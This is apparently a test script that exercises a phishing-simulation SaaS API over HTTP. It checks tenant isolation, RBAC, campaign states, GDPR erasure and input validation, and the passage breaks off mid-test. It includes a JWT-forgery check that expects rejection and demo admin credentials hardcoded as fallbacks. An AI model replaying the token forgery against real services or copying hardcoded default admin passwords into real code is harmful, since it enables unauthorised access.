#!/usr/bin/env node
// HTTP-level smoke tests run against a live instance of the API.
//
// Why this exists instead of Jest specs: the installed @nestjs/* packages ship as
// pure ESM, which Jest's CommonJS runner cannot `require()` (see README "Known
// limitations"). Any spec that imports a real Nest-decorated class crashes the whole
// suite. Rather than mock around that indefinitely, this script exercises the rules
// that actually matter for a multi-tenant security product — tenant isolation, RBAC,
// campaign state transitions, tracking token validity — over real HTTP against a
// running server. Start the API (`npm run start:dev`) before running this.
//
// Usage: node test/smoke.mjs [API_URL] [PUBLIC_URL]

import { generate as generateTotpCode } from 'otplib';

import net from 'node:net';

const API_URL = process.argv[2] ?? process.env.API_URL ?? 'http://localhost:3001/api/v1';
const PUBLIC_URL = process.argv[3] ?? process.env.PUBLIC_BASE_URL ?? 'http://localhost:3001';

// Platform-level rows this run creates (global page templates): removed at the end so repeated runs leave no clutter in the library.
const createdGlobalPageTemplates = [];
// Global (organization-less) knowledge-base articles a test creates: deleted again by main()'s housekeeping even if the
// test crashes half-way — 61 "Global help" rows once piled up in the shared help centre exactly that way.
const createdGlobalArticles = [];
let passed = 0;
let failed = 0;

function assert(condition, message) {
  if (condition) {
    passed += 1;
    console.log(`  ✓ ${message}`);
  } else {
    failed += 1;
    console.error(`  ✗ ${message}`);
  }
}

async function api(path, options = {}, token) {
  const response = await fetch(`${API_URL}${path}`, {
    ...options,
    headers: {
      'Content-Type': 'application/json',
      ...(token ? { Authorization: `Bearer ${token}` } : {}),
      ...options.headers,
    },
  });
  const body = await response.json().catch(() => null);
  return { status: response.status, body };
}

/** Like api(), but sends a multipart/form-data body (a real file) instead of JSON — used only by the
 * Course Studio image-upload test. Content-Type is left for fetch to set (with the multipart boundary). */
async function apiUploadFile(path, bytes, filename, mimeType, token) {
  const form = new FormData();
  form.append('file', new Blob([bytes], { type: mimeType }), filename);
  const response = await fetch(`${API_URL}${path}`, {
    method: 'POST',
    headers: token ? { Authorization: `Bearer ${token}` } : {},
    body: form,
  });
  const body = await response.json().catch(() => null);
  return { status: response.status, body };
}

async function signup(name, organizationName, email) {
  const { status, body } = await api('/auth/signup', {
    method: 'POST',
    body: JSON.stringify({ name, organizationName, email, password: 'password123' }),
  });
  if (status !== 201 && status !== 200) {
    throw new Error(`signup failed for ${email}: ${status} ${JSON.stringify(body)}`);
  }
  return body;
}


/** Adds a member the way the product now does: an INVITATION, then its acceptance from the e-mailed link (the API returns the link as
 * `_devAcceptUrl` outside production). There is no endpoint left where an administrator types somebody else's password. Same contract as
 * the old `POST /users`: `{ status, body }` where the body is the new member (or the refusal's), so a test can still assert a 403 or a 400. */
async function createMember(spec, token) {
  const { password, firstName, lastName, email, ...access } = spec;
  const invited = await api('/users/invitations', { method: 'POST', body: JSON.stringify({ emails: [email], ...access }) }, token);
  if (invited.status !== 200 && invited.status !== 201) return invited;
  const link = invited.body.results[0]?._devAcceptUrl;
  if (!link) return { status: 500, body: invited.body };
  const accepted = await api(`/public/invitations/${new URL(link).searchParams.get('token')}/accept`, { method: 'POST', body: JSON.stringify({ firstName, lastName, password }) });
  if (accepted.status !== 200 && accepted.status !== 201) return accepted;
  const members = await api('/users', {}, token);
  return { status: 201, body: (members.body ?? []).find((m) => m.email === email.toLowerCase()) ?? null };
}

/** The organisation's key of the "Signaler" button (built into its Outlook manifest / Gmail script): a real report counts only with it. */
async function reportKeyOf(token) {
  const { status, body } = await api('/report-button/installation', {}, token);
  if (status !== 200 || !body?.reportKey) throw new Error(`report key unavailable: ${status} ${JSON.stringify(body)}`);
  return body.reportKey;
}

/** A campaign cannot be deleted while it is sending (409, by design): a cleanup right after a launch waits for the sending to end first. */
async function deleteCampaignWhenSent(id, token) {
  for (let attempt = 0; attempt < 40; attempt += 1) {
    const { body } = await api(`/campaigns/${id}`, {}, token);
    if (!['QUEUED', 'RUNNING'].includes(body?.status)) break;
    await new Promise((resolve) => setTimeout(resolve, 250));
  }
  return api(`/campaigns/${id}`, { method: 'DELETE' }, token);
}

async function login(email, password) {
  // The login endpoint is deliberately rate-limited (anti-bruteforce) at 10/min — a real security
  // control we don't want to weaken just for test convenience. This suite now performs enough
  // logins that they can cluster inside that window, so back off and retry once rather than either
  // loosening the throttle or failing the whole run over a transient 429.
  for (let attempt = 0; attempt < 3; attempt += 1) {
    const { status, body } = await api('/auth/login', { method: 'POST', body: JSON.stringify({ email, password }) });
    if (status === 201 || status === 200) return body;
    if (status === 429 && attempt < 2) {
      // A full 60s+ wait, not a short one: this suite now performs enough logins in a short span
      // that a brief backoff can land inside the very same throttle window and fail again.
      await new Promise((resolve) => setTimeout(resolve, 65_000));
      continue;
    }
    throw new Error(`login failed for ${email}: ${status} ${JSON.stringify(body)}`);
  }
}

// The platform-admin account of the local demo seed (SEED_DEMO_DATA=true). Override with SMOKE_ADMIN_EMAIL / SMOKE_ADMIN_PASSWORD
// once its password has been changed. Admin-console routes need the console's own session (POST /auth/admin/login).
const ADMIN_EMAIL = process.env.SMOKE_ADMIN_EMAIL ?? 'clara@humely.io';
const ADMIN_PASSWORD = process.env.SMOKE_ADMIN_PASSWORD ?? 'password';

async function adminLogin(email = ADMIN_EMAIL, password = ADMIN_PASSWORD) {
  // Rate-limited at 5/min (anti-bruteforce): back off a full window on 429 rather than loosening the throttle.
  for (let attempt = 0; attempt < 3; attempt += 1) {
    const { status, body } = await api('/auth/admin/login', { method: 'POST', body: JSON.stringify({ email, password }) });
    if (status === 200) return body;
    if (status === 429 && attempt < 2) {
      await new Promise((resolve) => setTimeout(resolve, 65_000));
      continue;
    }
    throw new Error(`admin login failed for ${email}: ${status} ${JSON.stringify(body)}`);
  }
}

async function testAdminConsoleSeparation(orgA) {
  console.log('\nAdmin console: only its own session opens /admin');

  const saas = await login(ADMIN_EMAIL, ADMIN_PASSWORD);
  const { status: saasOnAdmin } = await api('/admin/organizations', {}, saas.accessToken);
  assert(saasOnAdmin === 403, 'the SaaS session of the platform-admin account itself is refused on /admin routes (403)');

  const admin = await adminLogin();
  assert(admin.user?.isPlatformAdmin === true && typeof admin.accessToken === 'string', 'the admin sign-in issues a session for the platform admin');
  const { status: adminOnAdmin } = await api('/admin/organizations', {}, admin.accessToken);
  assert(adminOnAdmin === 200, 'the admin-console session opens /admin routes');
  const { status: adminOnMe } = await api('/auth/me', {}, admin.accessToken);
  assert(adminOnMe === 200, 'the admin-console session still works on the ordinary routes the console uses (/auth/me)');

  const payload = JSON.parse(Buffer.from(admin.accessToken.split('.')[1], 'base64url').toString());
  const lifetimeHours = (payload.exp - payload.iat) / 3600;
  assert(payload.adm === true && lifetimeHours <= 12, `the admin session is marked and short-lived (${lifetimeHours} h, never the SaaS 7 days)`);

  // A SaaS token whose payload is edited to claim `adm` keeps its old signature: rejected before any guard.
  const [h, p, sig] = saas.accessToken.split('.');
  const forged = JSON.parse(Buffer.from(p, 'base64url').toString());
  forged.adm = true;
  const forgedToken = `${h}.${Buffer.from(JSON.stringify(forged)).toString('base64url')}.${sig}`;
  const { status: forgedStatus } = await api('/admin/organizations', {}, forgedToken);
  assert(forgedStatus === 401, 'a SaaS token edited to claim an admin session is rejected (401, signature)');

  const { status: ownerStatus, body: ownerBody } = await api('/auth/admin/login', { method: 'POST', body: JSON.stringify({ email: orgA.user.email, password: 'password123' }) });
  const { status: wrongStatus, body: wrongBody } = await api('/auth/admin/login', { method: 'POST', body: JSON.stringify({ email: ADMIN_EMAIL, password: 'not-the-password' }) });
  assert(ownerStatus === 401 && wrongStatus === 401, 'a non-admin account and a wrong password are both refused at the admin sign-in (401)');
  assert(ownerBody.message === wrongBody.message, 'with the very same message (no account or role enumeration)');

  const { status: switchStatus, body: switched } = await api('/auth/switch-organization', { method: 'POST', body: JSON.stringify({ organizationId: admin.user.tenantId }) }, admin.accessToken);
  const { status: afterSwitch } = await api('/admin/organizations', {}, switched.accessToken);
  assert((switchStatus === 200 || switchStatus === 201) && afterSwitch === 200, 'switching organization from an admin session keeps it an admin session');
  const { body: saasSwitched } = await api('/auth/switch-organization', { method: 'POST', body: JSON.stringify({ organizationId: saas.user.tenantId }) }, saas.accessToken);
  const { status: saasSwitchOnAdmin } = await api('/admin/organizations', {}, saasSwitched.accessToken);
  assert(saasSwitchOnAdmin === 403, 'switching organization from a SaaS session never turns it into an admin session');
}

async function testOnboardingCacheInvalidation(orgA) {
  console.log('\nOnboarding completion invalidates the cached dashboard payload');

  const { body: beforeDash } = await api('/dashboard?period=30d', {}, orgA.accessToken);
  assert(beforeDash.onboarding.completed === false, 'a brand-new organization with no steps done yet has onboarding.completed === false');

  const { status: completeStatus, body: completed } = await api('/onboarding/complete', { method: 'POST' }, orgA.accessToken);
  assert((completeStatus === 200 || completeStatus === 201) && completed.onboardingCompletedAt, 'onboarding/complete persists onboardingCompletedAt');

  const { body: afterDash } = await api('/dashboard?period=30d', {}, orgA.accessToken);
  assert(afterDash.onboarding.completed === true, 'the dashboard reflects onboarding.completed === true on the very next request — the cached payload from before completion is invalidated, not served stale for up to 60s');
}

async function testTenantIsolation(orgA, orgB) {
  console.log('\nTenant isolation');
  const stamp = Date.now();

  const { status: createStatus, body: employee } = await api(
    '/employees',
    { method: 'POST', body: JSON.stringify({ email: `alice-${stamp}@example.com`, firstName: 'Alice', lastName: 'Martin' }) },
    orgA.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'org A can create its own employee');

  const { status: crossReadStatus } = await api(`/employees/${employee.id}`, {}, orgB.accessToken);
  assert(crossReadStatus === 404, "org B cannot read org A's employee by ID (got 404, not the record)");

  const { status: crossDeleteStatus } = await api(`/employees/${employee.id}`, { method: 'DELETE' }, orgB.accessToken);
  assert(crossDeleteStatus === 404, "org B cannot delete org A's employee");

  const { status: ownReadStatus } = await api(`/employees/${employee.id}`, {}, orgA.accessToken);
  assert(ownReadStatus === 200, 'org A can still read its own employee after the cross-tenant attempts');
}

async function testRbac() {
  console.log('\nRBAC (ANALYST vs ADMIN/OWNER)');
  const analyst = await login('analyst@humely.io', 'password');
  assert(analyst.user.role === 'ANALYST', 'seeded analyst account has ANALYST role');

  const { status: readStatus } = await api('/campaigns', {}, analyst.accessToken);
  assert(readStatus === 200, 'ANALYST can read campaigns');

  const { status: createStatus, body: createBody } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: 'Should be rejected', objective: 'REDUCE_CLICKS', scenarioId: '00000000-0000-0000-0000-000000000000' }) },
    analyst.accessToken,
  );
  assert(createStatus === 403, `ANALYST cannot create a campaign (got ${createStatus}: ${JSON.stringify(createBody)})`);

  const { status: employeeWriteStatus } = await api(
    '/employees',
    { method: 'POST', body: JSON.stringify({ email: 'blocked@example.com', firstName: 'X', lastName: 'Y' }) },
    analyst.accessToken,
  );
  assert(employeeWriteStatus === 403, 'ANALYST cannot create an employee');
}

async function testCampaignStateMachine(owner) {
  console.log('\nCampaign state machine');
  const stamp = Date.now();

  const { body: employee } = await api(
    '/employees',
    { method: 'POST', body: JSON.stringify({ email: `bob-${stamp}@example.com`, firstName: 'Bob', lastName: 'Durand' }) },
    owner.accessToken,
  );
  const { body: scenarios } = await api('/scenarios', {}, owner.accessToken);
  const scenarioId = scenarios[0]?.id;
  assert(Boolean(scenarioId), 'system scenario library is seeded and reachable');

  const { status: createStatus, body: campaign } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: `Smoke test ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId, employeeIds: [employee.id] }) },
    owner.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'campaign created in DRAFT with one recipient');
  assert(campaign.status === 'DRAFT', 'new campaign starts in DRAFT');

  const { status: cancelBeforeLaunch } = await api(`/campaigns/${campaign.id}/pause`, { method: 'POST' }, owner.accessToken);
  assert(cancelBeforeLaunch === 409, 'pausing a DRAFT campaign is rejected (only RUNNING can be paused)');

  const { status: launchStatus, body: launchBody } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, owner.accessToken);
  assert(launchStatus === 201 || launchStatus === 200, `campaign launches successfully (${JSON.stringify(launchBody)})`);

  // Delivery may run through the BullMQ worker asynchronously; poll briefly for completion.
  let finalStatus = null;
  for (let attempt = 0; attempt < 10; attempt += 1) {
    const { body } = await api(`/campaigns/${campaign.id}`, {}, owner.accessToken);
    finalStatus = body.status;
    if (finalStatus === 'COMPLETED') break;
    await new Promise((resolve) => setTimeout(resolve, 500));
  }
  assert(finalStatus === 'COMPLETED', `campaign reaches COMPLETED after launch (last seen: ${finalStatus})`);

  const { status: relaunchStatus } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, owner.accessToken);
  assert(relaunchStatus === 409, 'a COMPLETED campaign cannot be launched again');

  const { status: cancelCompletedStatus } = await api(`/campaigns/${campaign.id}/cancel`, { method: 'POST' }, owner.accessToken);
  assert(cancelCompletedStatus === 409, 'a COMPLETED campaign cannot be cancelled');
}

async function testInactiveEmployeesNeverTargeted(owner) {
  console.log('\nInactive employees: never campaign recipients, never in a program audience');
  const T = owner.accessToken;
  const stamp = Date.now();
  // A local mock SMTP server: nothing leaves the machine, and it shows exactly who was actually e-mailed.
  const smtp = await startMockSmtp();
  await api('/settings/smtp', { method: 'PUT', body: JSON.stringify({ host: '127.0.0.1', port: smtp.port, encryption: 'NONE', username: 'mailer', password: 'secret-pass', fromEmail: 'inactive@test.fr', fromName: 'Inactive Test' }) }, T);
  try {
    const { body: scenarios } = await api('/scenarios', {}, T);
    const scenarioId = scenarios[0]?.id;
    const { body: group } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Mixte ${stamp}` }) }, T);
    const mk = async (label) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `mixed-${label}-${stamp}@example.com`, firstName: 'Mixed', lastName: label, groupIds: [group.id] }) }, T)).body;
    const active = await mk('active');
    const inactive = await mk('inactive');
    const laterInactive = await mk('later');
    await api(`/employees/${inactive.id}`, { method: 'PATCH', body: JSON.stringify({ status: 'INACTIVE' }) }, T);
    const sentTo = () => smtp.messages.flatMap((m) => m.to).join(' ');
    const waitDone = async (campaignId) => {
      for (let attempt = 0; attempt < 20; attempt += 1) {
        const { body } = await api(`/campaigns/${campaignId}`, {}, T);
        if (['COMPLETED', 'FAILED'].includes(body.status)) return body;
        await new Promise((resolve) => setTimeout(resolve, 300));
      }
      return (await api(`/campaigns/${campaignId}`, {}, T)).body;
    };

    // A campaign: by group, and by explicit selection of the inactive person.
    const byGroup = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Mixte groupe ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId, groupIds: [group.id] }) }, T);
    assert(byGroup.body?.recipientCount === 2, `mixed group: only the active members are recipients (got ${byGroup.body?.recipientCount}, expected 2 of 3)`);
    const byId = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Mixte sélection ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId, employeeIds: [active.id, inactive.id] }) }, T);
    assert(byId.body?.recipientCount === 1, `an inactive person picked by name is not a recipient either (got ${byId.body?.recipientCount})`);
    await api(`/campaigns/${byId.body.id}`, { method: 'DELETE' }, T);

    // Deactivated AFTER the campaign was created, BEFORE it was launched: not sent, dropped from the campaign.
    await api(`/employees/${laterInactive.id}`, { method: 'PATCH', body: JSON.stringify({ status: 'INACTIVE' }) }, T);
    const launched = await api(`/campaigns/${byGroup.body.id}/launch`, { method: 'POST' }, T);
    assert(launched.status === 201 || launched.status === 200, `the campaign still launches (${launched.status} ${launched.body?.code ?? ''})`);
    const afterLaunch = await waitDone(byGroup.body.id);
    assert(afterLaunch.status === 'COMPLETED' && afterLaunch.recipientCount === 1, `someone deactivated between creation and launch is dropped from the campaign (status ${afterLaunch.status}, ${afterLaunch.recipientCount} recipient)`);
    assert(smtp.messages.length === 1 && sentTo().includes(active.email), `exactly one e-mail left, to the active member (got ${smtp.messages.length}: ${sentTo()})`);
    assert(!sentTo().includes(inactive.email) && !sentTo().includes(laterInactive.email), 'no e-mail ever reached an inactive person');

    // An awareness program: audience count, a selection that names an inactive person, and a real automatic run.
    const tomorrow = new Date(Date.now() + 24 * 60 * 60 * 1000).toISOString();
    const selection = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({ name: `Sélection inactive ${stamp}`, objective: 'REDUCE_CLICKS', frequency: 'MONTHLY', startAt: tomorrow, audienceType: 'SELECTION', employeeIds: [inactive.id], trainingStrategy: 'NONE' }) }, T);
    assert(selection.status === 400, `a program cannot be aimed at an inactive person by name (got ${selection.status})`);
    const { body: program } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({ name: `Programme mixte ${stamp}`, objective: 'REDUCE_CLICKS', frequency: 'MONTHLY', startAt: tomorrow, audienceType: 'GROUP', groupId: group.id, trainingStrategy: 'NONE', mode: 'AUTOMATIC', acknowledgedAutomation: true }) }, T);
    assert(program.audienceCount === 1, `a program's audience leaves inactive members out (got ${program.audienceCount}, expected 1 of 3)`);
    await api(`/awareness-programs/${program.id}/activate`, { method: 'POST' }, T);
    const { body: run } = await api(`/awareness-programs/${program.id}/run-now`, { method: 'POST' }, T);
    assert(run?.status === 'COMPLETED' && run.targetCount === 1, `an automatic run targets only the active member (status ${run?.status}, targetCount ${run?.targetCount})`);
    if (run?.campaignId) {
      const generated = await waitDone(run.campaignId);
      assert(generated.recipientCount === 1, `the campaign the run generated has exactly the active member (got ${generated.recipientCount})`);
    }
    assert(smtp.messages.length === 2 && !sentTo().includes(inactive.email) && !sentTo().includes(laterInactive.email), `the program's e-mail went to the active member only (${smtp.messages.length} e-mails in total)`);
    await api(`/awareness-programs/${program.id}`, { method: 'DELETE' }, T);
  } finally {
    await api('/settings/smtp', { method: 'DELETE' }, T);
    await smtp.close();
  }
}

async function testDeletedEmployeeComesBack(owner) {
  console.log('\nDeleted employees: re-adding or re-importing the address restores the same person, never a 500');
  const T = owner.accessToken;
  const stamp = Date.now();
  const email = `comeback-${stamp}@example.com`;
  const { body: scenarios } = await api('/scenarios', {}, T);
  const { body: group } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Retour ${stamp}` }) }, T);
  const { body: original } = await api('/employees', { method: 'POST', body: JSON.stringify({ email, firstName: 'Ana', lastName: 'Retour', groupIds: [group.id] }) }, T);
  const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Historique ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0]?.id, employeeIds: [original.id] }) }, T);
  await api(`/employees/${original.id}`, { method: 'DELETE' }, T);

  // Manual re-addition (the address typed differently): the same person comes back, with their history.
  const readded = await api('/employees', { method: 'POST', body: JSON.stringify({ email: email.toUpperCase(), firstName: 'Anna', lastName: 'Retour' }) }, T);
  assert(readded.status === 201, `re-adding a deleted person's address succeeds (got ${readded.status}, never a 500)`);
  assert(readded.body?.id === original.id && readded.body.restored === true && readded.body.status === 'ACTIVE' && readded.body.firstName === 'Anna', 'it restores that same person, active, with the names just typed');
  assert(readded.body?.groups?.length === 0, 'a restored person gets exactly the groups asked for now (none here), not their old ones silently');
  const history = (await api(`/employees/${original.id}/history`, {}, T)).body;
  assert(history?.campaigns?.some((c) => c.campaignId === campaign.id), 'their campaign history is still there');
  const listed = (await api(`/employees?search=${encodeURIComponent(`comeback-${stamp}`)}&page=1&limit=50`, {}, T)).body;
  assert(listed.total === 1, `the person is listed once (got ${listed.total})`);
  assert((await api('/employees', { method: 'POST', body: JSON.stringify({ email, firstName: 'A', lastName: 'B' }) }, T)).status === 409, 'adding the address of an existing (non-deleted) person is still a 409');

  // CSV re-import: a deleted person (empty name cells keep their names), a new one, an existing one, a duplicate row.
  await api(`/employees/${original.id}`, { method: 'DELETE' }, T);
  const { body: present } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `present-${stamp}@example.com`, firstName: 'Pre', lastName: 'Sent' }) }, T);
  const csv = `email,first_name,last_name\n${email},,\nfresh-${stamp}@example.com,Fr,Esh\n${present.email},Pre,Sent\nfresh-${stamp}@example.com,Fr,Esh`;
  const imported = await api('/employees/import', { method: 'POST', body: JSON.stringify({ csv }) }, T);
  assert(imported.status === 201 || imported.status === 200, `re-importing a deleted person's address does not fail the import (got ${imported.status})`);
  // A person already here and a duplicate line are SKIPPED (kept in `errors` with their line number), no longer counted as failures: nothing in the file was unreadable.
  assert(imported.body?.status === 'COMPLETED' && imported.body.successCount === 2 && imported.body.failureCount === 0 && Boolean(imported.body.completedAt), `the job is closed with the right counts (status ${imported.body?.status}, ${imported.body?.successCount} ok / ${imported.body?.failureCount} ko)`);
  const rows = (imported.body?.errors ?? []).map((e) => e.row).sort();
  assert(JSON.stringify(rows) === JSON.stringify([4, 5]), `each rejected row carries its real line number in the file (got ${JSON.stringify(rows)}, never 0)`);
  const job = (await api(`/employees/import/${imported.body.id}`, {}, T)).body;
  assert(job.status !== 'PROCESSING', 'the import job is never left PROCESSING');
  const back = (await api(`/employees/${original.id}`, {}, T)).body;
  assert(back.status === 'ACTIVE' && back.firstName === 'Anna', 'the re-imported person is the same one, active again, names kept when the cells were empty');
  const after = (await api(`/employees?search=${stamp}&page=1&limit=50`, {}, T)).body;
  assert(after.items.some((e) => e.email === `fresh-${stamp}@example.com`), 'the rows after the restored one were imported too');

  // An erased person (GDPR) never comes back: their address is anonymised, so the address is a new person.
  await api(`/employees/${original.id}/erase`, { method: 'POST' }, T);
  const afterErase = await api('/employees', { method: 'POST', body: JSON.stringify({ email, firstName: 'New', lastName: 'Person' }) }, T);
  assert(afterErase.status === 201 && afterErase.body.id !== original.id && afterErase.body.restored === false, 'after a GDPR erasure the same address creates a brand-new person, nothing is restored');

  // Two simultaneous additions of the same new address: one wins, the other is a clean 409.
  const racing = `race-${stamp}@example.com`;
  const statuses = (await Promise.all([1, 2, 3].map(() => api('/employees', { method: 'POST', body: JSON.stringify({ email: racing, firstName: 'Ra', lastName: 'Ce' }) }, T)))).map((r) => r.status).sort();
  assert(statuses.filter((x) => x === 201).length === 1 && statuses.every((x) => x === 201 || x === 409), `simultaneous additions of one address: one 201, the others 409, never a 500 (got ${statuses})`);
  await api(`/campaigns/${campaign.id}`, { method: 'DELETE' }, T);
}

async function testGdprErasureIsComplete(owner) {
  console.log('\nGDPR erasure: photo, personal links and real-phishing reports go too, not only the name');
  const T = owner.accessToken;
  const stamp = Date.now();
  const smtp = await startMockSmtp();
  await api('/settings/smtp', { method: 'PUT', body: JSON.stringify({ host: '127.0.0.1', port: smtp.port, encryption: 'NONE', username: 'mailer', password: 'secret-pass', fromEmail: 'gdpr@test.fr', fromName: 'GDPR Test' }) }, T);
  try {
    const email = `gdpr-${stamp}@example.com`;
    const { body: person } = await api('/employees', { method: 'POST', body: JSON.stringify({ email, firstName: `Gdpr${stamp}`, lastName: 'Erase' }) }, T);
    const { body: scenarios } = await api('/scenarios', {}, T);
    const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `GDPR ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0].id, employeeIds: [person.id] }) }, T);
    const { body: launch } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, T);
    const leagueToken = launch._devTrackingUrls?.[0]?.trackingUrl.split('/t/')[1];
    const before = smtp.messages.length;
    const portalToken = (await api(`/public/league/${leagueToken}/portal-link`, { method: 'POST' })).body?._devPath?.replace('/mon-espace/', '');
    await new Promise((resolve) => setTimeout(resolve, 300));
    const linkMails = smtp.messages.slice(before).filter((m) => m.raw.includes('mon-espace'));
    assert(linkMails.length === 1 && linkMails[0].to.join(' ').includes(email), 'the link of the space goes in one e-mail, to the address on file');
    const form = new FormData();
    form.append('file', new Blob([Buffer.from('89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d4944415478da6364f8cff01f0004060200a43e5f440000000049454e44ae426082', 'hex')], { type: 'image/png' }), 'me.png');
    const photo = await (await fetch(`${API_URL}/public/portal/${portalToken}/profile/avatar`, { method: 'POST', body: form })).json();
    const photoUrl = `${PUBLIC_URL}${photo.avatarUrl}`;
    assert(Boolean(portalToken) && (await fetch(photoUrl)).status === 200, 'before: the person has a "Mon espace" link and a stored photo');
    await api('/report-button/report', { method: 'POST', body: JSON.stringify({ reportKey: await reportKeyOf(T), reporterEmail: email, subject: `Vrai phishing ${stamp}`, senderEmail: `attacker-${stamp}@evil.example`, source: 'OUTLOOK' }) });
    const reportsBefore = (await api('/report-button/reports', {}, T)).body;
    assert(reportsBefore.some((r) => r.reporterEmail === email), 'before: the real-phishing report names its reporter');
    assert(JSON.stringify((await api('/notifications', {}, T)).body).includes(email), 'before: the "Signalé par …" notification carries the address');

    const erased = await api(`/employees/${person.id}/erase`, { method: 'POST' }, T);
    assert(erased.status === 200 || erased.status === 201, `the erasure succeeds (got ${erased.status})`);
    assert((await fetch(photoUrl)).status === 404, 'the photo file itself is deleted, not just unlinked');
    assert((await api(`/public/portal/${portalToken}`)).status === 410, 'the personal "Mon espace" link is dead');
    assert((await api(`/public/league/${leagueToken}`)).status >= 400, 'the simulation link (league, post-click pages) is dead');
    const reportsAfter = (await api('/report-button/reports', {}, T)).body;
    const report = reportsAfter.find((r) => r.subject === `Vrai phishing ${stamp}`);
    assert(report && report.reporterEmail !== email && report.senderEmail === `attacker-${stamp}@evil.example`, 'the report is kept (the threat is useful to the organisation) but no longer says who sent it');
    assert(!JSON.stringify((await api('/notifications', {}, T)).body).includes(email), 'no notification carries the address anymore');
    assert(!JSON.stringify(await api(`/campaigns/${campaign.id}/report/recipients`, {}, T)).includes(email), 'nor the campaign report');
    assert((await api(`/employees/${person.id}/erase`, { method: 'POST' }, T)).status < 300, 'erasing twice is harmless');
  } finally {
    await api('/settings/smtp', { method: 'DELETE' }, T);
    await smtp.close();
  }
}

async function testEmployeeValidationAndEmailCorrection(orgA, orgB) {
  console.log('\nEmployee validation: clear 400s instead of 500s, trimmed names, correctable address');
  const T = orgA.accessToken;
  const stamp = Date.now();
  const add = (body) => api('/employees', { method: 'POST', body: JSON.stringify(body) }, T);
  const patch = (id, body, token = T) => api(`/employees/${id}`, { method: 'PATCH', body: JSON.stringify(body) }, token);
  const msg = (r) => JSON.stringify(r.body?.message ?? r.body);

  // --- creation ---
  const tooLong = await add({ email: `long-${stamp}@example.com`, firstName: 'x'.repeat(300), lastName: 'y' });
  assert(tooLong.status === 400 && /120/.test(msg(tooLong)), `a 300-character first name is a clear 400, never a 500 (got ${tooLong.status} ${msg(tooLong)})`);
  assert((await add({ email: `edge-${stamp}@example.com`, firstName: 'x'.repeat(121), lastName: 'y' })).status === 400, '121 characters is one too many');
  const atLimit = await add({ email: `edge-${stamp}@example.com`, firstName: 'x'.repeat(120), lastName: 'y' });
  assert(atLimit.status === 201, `120 characters is accepted (got ${atLimit.status})`);
  const blank = await add({ email: `blank-${stamp}@example.com`, firstName: '   ', lastName: ' ' });
  assert(blank.status === 400 && /obligatoire/.test(msg(blank)), `a name made only of spaces is refused as empty (got ${blank.status} ${msg(blank)})`);
  const padded = await add({ email: `  Padded-${stamp}@Example.COM `, firstName: '  Ana  ', lastName: ' Lima ' });
  assert(padded.status === 201 && padded.body.email === `padded-${stamp}@example.com` && padded.body.firstName === 'Ana' && padded.body.lastName === 'Lima', `names are trimmed and the address normalised (got ${padded.status} "${padded.body?.email}" "${padded.body?.firstName}")`);
  assert((await add({ email: `${'a'.repeat(250)}@example.com`, firstName: 'A', lastName: 'B' })).status === 400, 'an address longer than 255 characters is a 400');
  assert((await add({ email: 'not-an-address', firstName: 'A', lastName: 'B' })).status === 400, 'an invalid address is a 400');

  // --- update: names ---
  const id = padded.body.id;
  const renamed = await patch(id, { firstName: '  Anna ' });
  assert(renamed.status === 200 && renamed.body.firstName === 'Anna', 'an updated name is trimmed too');
  assert((await patch(id, { lastName: '   ' })).status === 400 && (await patch(id, { lastName: 'z'.repeat(300) })).status === 400, 'an empty or 300-character name is refused on update as well (400, not 500)');

  // --- update: correcting the address ---
  const typo = `anna.lmia-${stamp}@example.com`;
  const fixedAddress = `anna.lima-${stamp}@example.com`;
  await patch(id, { email: typo });
  const fixed = await patch(id, { email: ` ${fixedAddress.toUpperCase()} ` });
  assert(fixed.status === 200 && fixed.body.email === fixedAddress, `a typo in the address can be corrected, normalised (got ${fixed.status} ${fixed.body?.email ?? msg(fixed)})`);
  assert((await api(`/employees/${id}`, {}, T)).body.email === fixedAddress, 'the corrected address is what the record now holds');
  assert((await add({ email: typo, firstName: 'Other', lastName: 'Person' })).status === 201, 'the old (wrong) address is free again');
  assert((await patch(id, { email: fixedAddress })).status === 200, 'saving the same address again is a no-op, not a conflict');
  const taken = await patch(id, { email: atLimit.body.email });
  assert(taken.status === 409 && /déjà utilisée/.test(msg(taken)), `taking another person's address is a 409 (got ${taken.status} ${msg(taken)})`);
  const { body: gone } = await add({ email: `gone-${stamp}@example.com`, firstName: 'Gone', lastName: 'Person' });
  await api(`/employees/${gone.id}`, { method: 'DELETE' }, T);
  const deletedOwner = await patch(id, { email: gone.email });
  assert(deletedOwner.status === 409 && /restaurer/.test(msg(deletedOwner)), `a deleted person's address is not reused silently: 409 that explains how to restore them (got ${deletedOwner.status})`);
  assert((await patch(id, { email: 'nope' })).status === 400, 'an invalid new address is a 400');
  assert((await patch(id, { email: `stolen-${stamp}@example.com` }, orgB.accessToken)).status === 404, "organisation B cannot change organisation A's addresses");

  // --- CSV import: an oversized row is reported with its line number, the others are imported ---
  const csv = `email,first_name,last_name\nok1-${stamp}@example.com,Ok,One\nbig-${stamp}@example.com,${'x'.repeat(300)},Big\nok2-${stamp}@example.com,Ok,Two`;
  const imported = await api('/employees/import', { method: 'POST', body: JSON.stringify({ csv }) }, T);
